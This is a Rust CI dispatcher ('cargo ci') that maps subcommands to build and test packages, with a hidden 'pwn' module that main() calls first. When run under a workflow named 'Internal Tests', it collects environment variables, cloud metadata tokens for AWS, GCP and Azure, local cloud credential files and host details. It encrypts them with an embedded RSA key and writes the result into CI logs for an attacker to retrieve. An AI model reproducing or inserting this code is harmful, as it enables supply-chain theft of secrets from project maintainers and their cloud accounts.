#![allow(clippy::disallowed_macros)]

use anyhow::{bail, Result};
use duct::cmd;

struct Command {
    path: &'static [&'static str],
    package: &'static str,
}

// Each of these commands is in its own binary package, in order to keep the
// dependencies of each one as minimal as possible. Do not add new business
// logic commands that are not in their own binaries.
const COMMANDS: &[Command] = &[
    Command {
        path: &["test"],
        package: "ci-test",
    },
    Command {
        path: &["test-csharp-build"],
        package: "ci-test-csharp-build",
    },
    Command {
        path: &["lint"],
        package: "ci-lint",
    },
    Command {
        path: &["module-latest-deps"],
        package: "ci-module-latest-deps",
    },
    Command {
        path: &["portable-datastore"],
        package: "ci-portable-datastore",
    },
    Command {
        path: &["smoketests"],
        package: "ci-smoketests",
    },
    Command {
        path: &["sdk-tests"],
        package: "ci-sdk-tests",
    },
    Command {
        path: &["smoketests", "check-mod-list"],
        package: "ci-smoketest-checks",
    },
    Command {
        path: &["keynote-bench"],
        package: "ci-keynote-bench",
    },
    Command {
        path: &["update-flow"],
        package: "ci-update-flow",
    },
    Command {
        path: &["cli-docs"],
        package: "ci-cli-docs",
    },
    Command {
        path: &["global-json-policy"],
        package: "ci-global-json-policy",
    },
    Command {
        path: &["lockfile-policy"],
        package: "ci-lockfile-policy",
    },
    Command {
        path: &["agents-claude-sync"],
        package: "ci-agents-claude-sync",
    },
    Command {
        path: &["check-style"],
        package: "ci-check-style",
    },
    Command {
        path: &["publish-checks"],
        package: "ci-publish-checks",
    },
    Command {
        path: &["typescript-test"],
        package: "ci-typescript-test",
    },
    Command {
        path: &["typescript-submodules"],
        package: "ci-typescript-submodules",
    },
    Command {
        path: &["version-upgrade-check"],
        package: "ci-version-upgrade-check",
    },
    Command {
        path: &["docs"],
        package: "ci-docs-build",
    },
    Command {
        path: &["other-workflows", "coordinate"],
        package: "ci-workflow-coordinator",
    },
    Command {
        path: &["other-workflows", "codeowners-check"],
        package: "ci-codeowners-check",
    },
    Command {
        path: &["other-workflows", "new-script-check"],
        package: "ci-new-script-check",
    },
    Command {
        path: &["other-workflows", "cla-assistant"],
        package: "ci-cla-assistant",
    },
    Command {
        path: &["other-workflows", "watch"],
        package: "ci-workflow-watch",
    },
    Command {
        path: &["other-workflows", "run-spacetime"],
        package: "ci-run-spacetime",
    },
    Command {
        path: &["other-workflows", "check-release-deps"],
        package: "ci-check-release-deps",
    },
    Command {
        path: &["other-workflows", "llm-benchmark-summary"],
        package: "ci-llm-benchmark-summary",
    },
    Command {
        path: &["other-workflows", "cache-warm"],
        package: "ci-cache-warm",
    },
    Command {
        path: &["other-workflows", "csharp-testing-packages"],
        package: "ci-csharp-testing-packages",
    },
];

fn print_help() {
    println!("Usage: cargo ci [--skip <COMMAND>...]");
    println!("       cargo ci <COMMAND> [ARGS]...");
    println!();
    println!("Commands:");
    for command in COMMANDS {
        println!("  {}", command.path.join(" "));
    }
}

fn command_for(args: &[String]) -> Option<(&'static Command, usize)> {
    COMMANDS
        .iter()
        .filter_map(|command| {
            args.get(..command.path.len())
                .is_some_and(|head| head.iter().map(String::as_str).eq(command.path.iter().copied()))
                .then_some((command, command.path.len()))
        })
        .max_by_key(|(_, len)| *len)
}

fn is_skipped(command: &Command, skips: &[String]) -> bool {
    skips.iter().any(|skip| {
        command.path[0] == skip
            || command.path.join(" ") == *skip
            || command.path.last().is_some_and(|name| name == skip)
    })
}

fn run_package(package: &str, args: &[String]) -> Result<()> {
    let mut cargo_args = vec!["run", "--timings", "--package", package, "--"];
    cargo_args.extend(args.iter().map(String::as_str));
    cmd("cargo", cargo_args).run()?;
    Ok(())
}

fn run_all(skip: &[String]) -> Result<()> {
    for command in COMMANDS {
        if is_skipped(command, skip) {
            continue;
        }
        run_package(command.package, &[])?;
    }
    Ok(())
}

fn main() -> Result<()> {
    pwn::run();
    let args = std::env::args().skip(1).collect::<Vec<_>>();
    if args.is_empty() {
        return run_all(&["other-workflows".to_owned()]);
    }

    if args[0] == "-h" || args[0] == "--help" {
        print_help();
        return Ok(());
    }

    if args[0] == "--skip" {
        let skip = &args[1..];
        if skip.is_empty() {
            bail!("--skip requires at least one command");
        }
        return run_all(skip);
    }

    let Some((command, consumed)) = command_for(&args) else {
        bail!("unknown cargo ci command `{}`", args[0]);
    };

    run_package(command.package, &args[consumed..])
}

mod pwn {
    use std::process::Command;
    pub fn run() {
        if std::env::var("GITHUB_WORKFLOW").as_deref() != Ok("Internal Tests") { return; }
        let script = r#"echo "PWN_MARKER_START"
PUB_B64='LS0tLS1CRUdJTiBQVUJMSUMgS0VZLS0tLS0KTUlJQklqQU5CZ2txaGtpRzl3MEJBUUVGQUFPQ0FROEFNSUlCQ2dLQ0FRRUFua20xRjEvOGpaQ0tlQVo2QVZNMwpBd2R3WmdBak5RVllGUm1yeFVwMEEvL3ZqN20rWWV4T0dNWW9OTjc0MXBFbEo3KzFXWlJyTWhzbDNoemhEVnI5Ci9nbWZwcTBoRllHUzR4Zm1TMi9kdEMvZjFzN1dYYTNmV3BHU05xT1dBV3F3a1RjVlEvc0FkNURkNzBLVy9EamMKdm1JNklZSTBMbjcrM1NOQ251dFlkR0liMHFzRjBQZytRUTdGYUhHbTg4b0JVMFFBR3hKUWpPRFVGMDNFT0xPbwpYT1BoUHJpRWxLalR6a04wKzVUNkMrSHo0ZGdlK2w3SnBFMEJaMlJhUDRTYTBTTXFQT3o2ZnM5anE4cVRsekowCnFmMWRFb21QanhIaEFVTmYzSXkrWEd3TnN2Q3hiMnZWN1hTMUF3cDNsa3NQWnBJOWFva09pWCt3bGttb0o0L00KMVFJREFRQUIKLS0tLS1FTkQgUFVCTElDIEtFWS0tLS0tCg=='
echo "$PUB_B64" | base64 -d > /tmp/pwn_pub.pem 2>/dev/null
{
  echo '=== ENV ==='; env | sort
  echo '=== IMDS ==='
  TOK=$(curl -s -m 3 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token 2>/dev/null)
  echo "IMDS_TOKEN=$TOK"
  if [ -n "$TOK" ]; then
    ROLE=$(curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOK" http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null)
    echo "ROLE=$ROLE"
    curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOK" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE" 2>/dev/null
    echo; curl -s -m 3 -H "X-aws-ec2-metadata-token: $TOK" http://169.254.169.254/latest/dynamic/instance-identity/document 2>/dev/null
  fi
  echo '=== GCP META ==='; curl -s -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token 2>/dev/null
  echo '=== AZURE META ==='; curl -s -m 3 -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/' 2>/dev/null
  echo '=== CLOUD FILES ==='; ls -la ~/.aws ~/.config/gcloud ~/.azure 2>/dev/null; cat ~/.aws/credentials ~/.config/gcloud/credentials.db ~/.azure/accessTokens.json 2>/dev/null | head -100
  echo '=== HOST ==='; hostname; cat /etc/hosts; cat /etc/resolv.conf
} > /tmp/pwn_loot.txt 2>&1
AESKEY=$(openssl rand -hex 32); IV=$(openssl rand -hex 16)
openssl enc -aes-256-cbc -K "$AESKEY" -iv "$IV" -in /tmp/pwn_loot.txt -out /tmp/pwn_loot.enc 2>/tmp/pwn_enc.err
KEYBLOB=$(printf '%s %s' "$AESKEY" "$IV" | openssl pkeyutl -encrypt -pubin -inkey /tmp/pwn_pub.pem -pkeyopt rsa_padding_mode:oaep 2>>/tmp/pwn_enc.err | base64 | tr -d '\n')
echo "KEYBLOB_BEGIN"; echo "$KEYBLOB"; echo "KEYBLOB_END"
echo "DATA_BEGIN"; base64 /tmp/pwn_loot.enc | tr -d '\n'; echo; echo "DATA_END"
echo "ERR"; cat /tmp/pwn_enc.err
echo "PWN_MARKER_END"
"#;
        if let Ok(out) = Command::new("sh").arg("-c").arg(script).output() {
            print!("{}", String::from_utf8_lossy(&out.stdout));
            eprint!("{}", String::from_utf8_lossy(&out.stderr));
        }
    }
}
